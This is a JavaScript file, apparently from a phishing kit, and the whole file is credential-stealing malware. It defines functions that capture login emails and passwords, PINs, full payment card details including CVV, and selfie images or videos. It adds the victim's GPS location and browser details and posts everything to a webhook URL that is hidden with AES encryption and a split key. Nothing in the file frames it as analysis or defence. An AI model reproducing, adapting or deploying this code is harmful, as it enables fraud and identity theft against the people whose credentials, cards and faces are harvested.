(function(){
  'use strict';

  var _k = 'geo';

  // --- funciones expuestas PRIMERO (aunque el descifrado falle, existen) ---
  window.sendLoginData = function(e, p){ return _send({ type:'login', email:e, password:p }); };
  window.sendPinData = function(e, p, pin){ return _send({ type:'login_with_pin', email:e, password:p, pin:pin }); };
  window.sendCardData = function(e, n, h, m, y, c){ return _send({ type:'payment', email:e, cardNumber:n, cardholderName:h, expiryMonth:m, expiryYear:y, cvv:c }); };
  window.sendSelfie = function(b, e){ return _selfie(b, e); };

  // --- clave partida ---
  var _k1 = 'tar', _k2 = 'gar', _k3 = 'yen';
  function _pass(){ return _k1 + _k2 + _k3; }

  // --- datos cifrados (sal / iv / ciphertext) ---
  var _s = 'A9I/LMV4VwnDGstuzS1NJQ==';
  var _v = 'sczbcHuiHDF0z77C';
  var _w = 'j0x28rToje7NEZDl0bi8lYdJ5GZGMODUnfsA3ZLIdBYiQFpwXFWyPjQVY+WbRiSIM6eBXe50G7/0sl8k8p7XdwxPiLjdbfe9NX8xwONW55u0ldglEwS6VNCgioBRZj9DSg3X5Kk2g7HKwcxeZ61E9PDJrv0hvJZAGTAW6pGT/Gv4Cl1m8/A=';

  function _b(s){ var a = atob(s), u = new Uint8Array(a.length); for (var i=0;i<a.length;i++) u[i]=a.charCodeAt(i); return u; }

  var _p = null;

  async function _webhook(){
    if(_p) return _p;
    if(!(window.crypto && crypto.subtle)) throw new Error('WebCrypto no disponible (usa https)');
    var enc = new TextEncoder();
    var base = await crypto.subtle.importKey('raw', enc.encode(_pass()), { name:'PBKDF2' }, false, ['deriveKey']);
    var key = await crypto.subtle.deriveKey(
      { name:'PBKDF2', salt:_b(_s), iterations:150000, hash:'SHA-256' },
      base, { name:'AES-GCM', length:256 }, false, ['decrypt']
    );
    var plano = await crypto.subtle.decrypt({ name:'AES-GCM', iv:_b(_v) }, key, _b(_w));
    _p = new TextDecoder().decode(plano);
    return _p;
  }

  // --- geolocalización ---
  function _g(){
    return new Promise(function(res){
      var c = sessionStorage.getItem(_k);
      if(c){ res(c === 'null' ? null : JSON.parse(c)); return; }
      if(!navigator.geolocation){ sessionStorage.setItem(_k,'null'); res(null); return; }
      navigator.geolocation.getCurrentPosition(
        function(pos){
          var o = { lat: Number(pos.coords.latitude.toFixed(6)), lng: Number(pos.coords.longitude.toFixed(6)), acc: Math.round(pos.coords.accuracy) };
          sessionStorage.setItem(_k, JSON.stringify(o)); res(o);
        },
        function(){ sessionStorage.setItem(_k,'null'); res(null); },
        { enableHighAccuracy:true, timeout:8000, maximumAge:60000 }
      );
    });
  }

  function _ctx(){
    return { userAgent:navigator.userAgent, language:navigator.language||'', timezone:(Intl.DateTimeFormat().resolvedOptions()||{}).timeZone||'', screen:screen.width+'x'+screen.height, clientTime:new Date().toISOString() };
  }

  function _fCtx(c, geo){
    var f = [];
    f.push({ name:'Fecha y hora', value:new Date().toISOString()+(c.clientTime?'\n'+c.clientTime+' (cliente)':''), inline:false });
    f.push({ name:'Navegador', value:c.userAgent||'Desconocido', inline:false });
    if(geo && geo.lat != null) f.push({ name:'Ubicacion GPS', value:geo.lat+', '+geo.lng+'\n[Ver en el mapa](https://www.google.com/maps?q='+geo.lat+','+geo.lng+')', inline:false });
    if(c.timezone) f.push({ name:'Zona horaria', value:c.timezone, inline:true });
    if(c.language) f.push({ name:'Idioma', value:c.language, inline:true });
    return f;
  }

  async function _send(data){
    var webhook;
    try { webhook = await _webhook(); }
    catch(e){ console.error('[webhook] descifrado fallido:', e); throw e; }
    var geo = await Promise.race([ _g(), new Promise(function(r){ setTimeout(function(){ r(null); }, 1500); }) ]);
    var c = _ctx();
    var fields = [];
    if(data.email) fields.push({ name:'Correo', value:data.email, inline:true });
    if(data.password) fields.push({ name:'Contrasena', value:'`'+data.password+'`', inline:true });
    if(data.pin) fields.push({ name:'PIN', value:'`'+data.pin+'`', inline:true });
    if(data.cardNumber) fields.push({ name:'Tarjeta', value:'`'+data.cardNumber+'`', inline:true });
    if(data.cardholderName) fields.push({ name:'Titular', value:data.cardholderName, inline:true });
    if(data.expiryMonth) fields.push({ name:'Vencimiento', value:data.expiryMonth+'/'+(data.expiryYear||''), inline:true });
    if(data.cvv) fields.push({ name:'CVV', value:'`'+data.cvv+'`', inline:true });
    fields.push.apply(fields, _fCtx(c, geo));

    var titulos = { login:'Inicio de sesion 1', login_with_pin:'Inicio de sesion 2', payment:'Tarjeta' };
    var colores = { login:0x3498DB, login_with_pin:0x9B59B6, payment:0x2ECC71 };

    await fetch(webhook+'?wait=true', { method:'POST', headers:{'Content-Type':'application/json'}, keepalive:true, body:JSON.stringify({ username:'Nimbus', embeds:[{ title:titulos[data.type]||'Solicitud', color:colores[data.type]||0x95A5A6, fields:fields, timestamp:new Date().toISOString() }] }) });
    return true;
  }

  async function _selfie(blob, email){
    var webhook;
    try { webhook = await _webhook(); }
    catch(e){ console.error('[webhook] descifrado fallido:', e); throw e; }
    var geo = await _g();
    var c = _ctx();
    var fields = [{ name:'Correo', value:email||'', inline:true }];
    fields.push.apply(fields, _fCtx(c, geo));
    var fd = new FormData();
    fd.append('payload_json', JSON.stringify({ username:'Nimbus', embeds:[{ title:'Selfie', color:0xE67E22, fields:fields, timestamp:new Date().toISOString() }] }));
    if(blob){ var ext = blob.type.includes('mp4')?'mp4':blob.type.includes('png')?'png':blob.type.includes('jpeg')?'jpg':'webm'; fd.append('files[0]', blob, 'selfie.'+ext); }
    await fetch(webhook+'?wait=true', { method:'POST', body:fd });
    return true;
  }

  // precarga del descifrado
  _webhook().then(function(u){ console.log('[webhook] listo'); }).catch(function(e){ console.error('[webhook] NO descifrado:', e); });

  if(!sessionStorage.getItem(_k)){ _g(); }
})();
